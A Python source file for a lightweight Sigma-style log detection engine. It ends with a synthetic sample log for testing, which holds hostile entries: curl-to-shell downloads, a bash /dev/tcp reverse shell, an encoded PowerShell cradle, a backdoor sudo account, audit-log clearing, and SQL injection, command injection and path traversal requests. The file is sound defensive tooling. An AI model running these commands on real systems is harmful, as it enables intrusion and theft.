"""Sable log analyzer - a lightweight, Sigma-style detection engine over log text.

Rules live in sable/rules/log_rules.json and support three kinds:
  line      - one or more regexes; any match fires
  threshold - regex with optional capture group; fires when one group repeats >= N times
  sequence  - many failures from one group followed by a successful login from that group
It is NOT a full Sigma engine (no full YAML/taxonomy support) - see README.
"""
from __future__ import annotations

import json
import re
from collections import Counter, defaultdict
from pathlib import Path

from .util import SEV_RANK, now_iso, truncate

RULES_PATH = Path(__file__).parent / "rules" / "log_rules.json"
MAX_LINES = 50000


def _load_rules():
    compiled = []
    try:
        with open(RULES_PATH, "r", encoding="utf-8") as f:
            data = json.load(f)
    except Exception:
        return compiled
    for r in data.get("rules", []):
        try:
            c = dict(r)
            c["_patterns"] = [re.compile(p) for p in r.get("patterns", [])]
            if r.get("pattern"):
                c["_rx"] = re.compile(r["pattern"])
            if r.get("fail_pattern"):
                c["_fail"] = re.compile(r["fail_pattern"])
            if r.get("success_pattern"):
                c["_succ"] = re.compile(r["success_pattern"])
            compiled.append(c)
        except re.error:
            continue
    return compiled


_RULES = None


def _rules():
    global _RULES
    if _RULES is None:
        _RULES = _load_rules()
    return _RULES


def _make_finding(rule, detail, evidence):
    return {
        "severity": rule.get("severity", "medium"),
        "title": rule.get("title", rule.get("id", "Log detection")),
        "detail": detail,
        "advice": rule.get("advice", ""),
        "mitre": rule.get("mitre"),
        "evidence": truncate(evidence, 300),
        "rule": rule.get("id"),
        "category": "log",
    }


def analyze_logs(text: str, filename: str = "pasted.log", max_lines: int = MAX_LINES) -> dict:
    text = "" if text is None else str(text)
    all_lines = text.splitlines()
    total = len(all_lines)
    truncated = total > max_lines
    lines = all_lines[:max_lines]
    rules = _rules()
    findings = []
    notes = []
    if not lines:
        return {"source": filename, "lines": 0, "truncated": False, "findings": [], "notes": ["The log text is empty."], "checked_at": now_iso()}
    if truncated:
        notes.append(f"Only the first {max_lines} lines were analysed ({total} lines supplied).")

    for rule in rules:
        kind = rule.get("kind", "line")
        rid = rule.get("id")
        if kind == "line":
            count = 0
            samples = []
            for idx, line in enumerate(lines, 1):
                for rx in rule.get("_patterns", []):
                    if rx.search(line):
                        count += 1
                        if len(samples) < 3:
                            samples.append(f"L{idx}: {truncate(line, 180)}")
                        break
            if count:
                evidence = " | ".join(samples)
                detail = f"{rule.get('description', rule.get('title'))} Matched {count} line(s) in {filename}."
                findings.append(_make_finding(rule, detail, evidence))
        elif kind == "threshold":
            rx = rule.get("_rx")
            if not rx:
                continue
            grp = rule.get("group")
            threshold = int(rule.get("threshold", 5))
            counts = Counter()
            samples = defaultdict(list)
            for idx, line in enumerate(lines, 1):
                m = rx.search(line)
                if not m:
                    continue
                try:
                    key = m.group(grp) if grp else "_all"
                except Exception:
                    key = "_all"
                counts[key] += 1
                if len(samples[key]) < 2:
                    samples[key].append(f"L{idx}: {truncate(line, 160)}")
            fired = [(k, n) for k, n in counts.items() if n >= threshold]
            fired.sort(key=lambda kv: -kv[1])
            for key, n in fired[:8]:
                who = "" if key == "_all" else f" from {key}"
                detail = f"{rule.get('description', rule.get('title'))} Found {n} matching events{who} in {filename} (threshold {threshold})."
                findings.append(_make_finding(rule, detail, " | ".join(samples[key])))
        elif kind == "sequence":
            fail_rx, succ_rx = rule.get("_fail"), rule.get("_succ")
            if not fail_rx or not succ_rx:
                continue
            fail_grp = rule.get("fail_group")
            succ_grp = rule.get("success_group")
            fail_threshold = int(rule.get("fail_threshold", 5))
            fail_counts = Counter()
            fail_samples = defaultdict(list)
            success = []  # (lineno, group, line)
            for idx, line in enumerate(lines, 1):
                m = fail_rx.search(line)
                if m:
                    try:
                        key = m.group(fail_grp)
                    except Exception:
                        key = "_all"
                    fail_counts[key] += 1
                    if len(fail_samples[key]) < 2:
                        fail_samples[key].append(f"L{idx}: {truncate(line, 150)}")
                m2 = succ_rx.search(line)
                if m2:
                    try:
                        key = m2.group(succ_grp)
                    except Exception:
                        key = "_all"
                    success.append((idx, key, line))
            seen = set()
            for idx, key, line in success:
                if key in seen:
                    continue
                if fail_counts.get(key, 0) >= fail_threshold:
                    seen.add(key)
                    detail = (f"{rule.get('description', rule.get('title'))} {fail_counts[key]} failed attempts from {key}, "
                              f"then a successful login at line {idx} in {filename}.")
                    evidence = " | ".join(fail_samples[key][:2] + [f"L{idx}: {truncate(line, 170)}"])
                    findings.append(_make_finding(rule, detail, evidence))
    findings.sort(key=lambda f: -SEV_RANK.get(f.get("severity", "info"), 0))
    findings = findings[:30]
    if not findings:
        notes.append("No detection rules fired. That does not prove the log is clean - rules only cover common patterns.")
    return {
        "source": filename, "lines": len(lines), "total_lines": total, "truncated": truncated,
        "findings": findings, "rules_total": len(rules), "matched_rules": len(findings),
        "checked_at": now_iso(), "notes": notes,
    }


SAMPLE_LOG = """# Synthetic sample log for testing Sable. All IPs are documentation ranges. Not real traffic.
Dec 24 09:01:02 flux sshd[2211]: Failed password for invalid user admin from 203.0.113.45 port 51422 ssh2
Dec 24 09:01:05 flux sshd[2213]: Failed password for invalid user root from 203.0.113.45 port 51423 ssh2
Dec 24 09:01:09 flux sshd[2217]: Failed password for deploy from 203.0.113.45 port 51427 ssh2
Dec 24 09:01:12 flux sshd[2219]: Failed password for deploy from 203.0.113.45 port 51431 ssh2
Dec 24 09:01:16 flux sshd[2221]: Failed password for deploy from 203.0.113.45 port 51439 ssh2
Dec 24 09:01:19 flux sshd[2224]: Failed password for deploy from 203.0.113.45 port 51440 ssh2
Dec 24 09:02:01 flux sshd[2260]: Accepted password for deploy from 203.0.113.45 port 51455 ssh2
Dec 24 09:05:00 flux sshd[2301]: Invalid user test from 198.51.100.23 port 40001 ssh2
Dec 24 09:05:02 flux sshd[2302]: Invalid user oracle from 198.51.100.23 port 40002 ssh2
Dec 24 09:05:04 flux sshd[2303]: Invalid user postgres from 198.51.100.23 port 40003 ssh2
Dec 24 09:05:06 flux sshd[2304]: Invalid user ubuntu from 198.51.100.23 port 40004 ssh2
Dec 24 09:05:08 flux sshd[2305]: Invalid user pi from 198.51.100.23 port 40005 ssh2
Dec 24 09:07:11 flux sshd[2310]: Accepted publickey for root from 192.0.2.10 port 51000 ssh2
Dec 24 09:08:10 flux sudo: deploy : authentication failure ; TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/id
Dec 24 09:08:15 flux sudo: deploy : authentication failure ; TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/id
Dec 24 09:08:20 flux sudo: deploy : user NOT authorized ; TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash
Dec 24 09:10:00 flux useradd[2401]: new user: name=backdoor, UID=1002, GID=1002, home=/home/backdoor, shell=/bin/bash
Dec 24 09:11:00 flux usermod[2410]: add 'backdoor' to group 'sudo'
Dec 24 09:12:00 flux CRON[2450]: (backdoor) CMD=curl -s http://203.0.113.99/x.sh | sh
Dec 24 09:13:10 WIN-HOST Microsoft-Windows-PowerShell: powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA
Dec 24 09:13:40 flux bash[2470]: curl -s http://203.0.113.99/stage2.sh | bash
Dec 24 09:14:00 flux bash[2471]: bash -i >& /dev/tcp/203.0.113.99/4444 0>&1
Dec 24 09:20:01 WIN-HOST WinEventLog:Security Event ID 4625 An account failed to log on. Account Name: administrator Source IP: 203.0.113.77
Dec 24 09:20:04 WIN-HOST WinEventLog:Security Event ID 4625 An account failed to log on. Account Name: administrator Source IP: 203.0.113.77
Dec 24 09:20:07 WIN-HOST WinEventLog:Security Event ID 4625 An account failed to log on. Account Name: administrator Source IP: 203.0.113.77
Dec 24 09:20:10 WIN-HOST WinEventLog:Security Event ID 4625 An account failed to log on. Account Name: administrator Source IP: 203.0.113.77
Dec 24 09:20:13 WIN-HOST WinEventLog:Security Event ID 4625 An account failed to log on. Account Name: administrator Source IP: 203.0.113.77
Dec 24 09:20:16 WIN-HOST WinEventLog:Security Event ID 4625 An account failed to log on. Account Name: administrator Source IP: 203.0.113.77
Dec 24 09:21:00 WIN-HOST WinEventLog:System Event ID 7045 A service was installed in the system. Service Name: UpdaterSvc Image Path: C:\\Users\\Public\\svc.exe
Dec 24 09:22:00 WIN-HOST WinEventLog:Security Event ID 1102 The audit log was cleared.
203.45.67.89 - - [24/Dec/2026:09:30:01 +0000] "GET /product.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users HTTP/1.1" 200 512 "-" "sqlmap/1.8.2#stable (https://sqlmap.org)"
203.45.67.89 - - [24/Dec/2026:09:30:05 +0000] "GET /index.php?cmd=whoami HTTP/1.1" 200 33 "-" "Mozilla/5.0"
203.45.67.89 - - [24/Dec/2026:09:30:09 +0000] "GET /download?file=../../../../etc/passwd HTTP/1.1" 200 1400 "-" "Mozilla/5.0"
198.51.100.60 - - [24/Dec/2026:09:31:00 +0000] "GET / HTTP/1.1" 200 1024 "-" "Mozilla/5.0"
"""
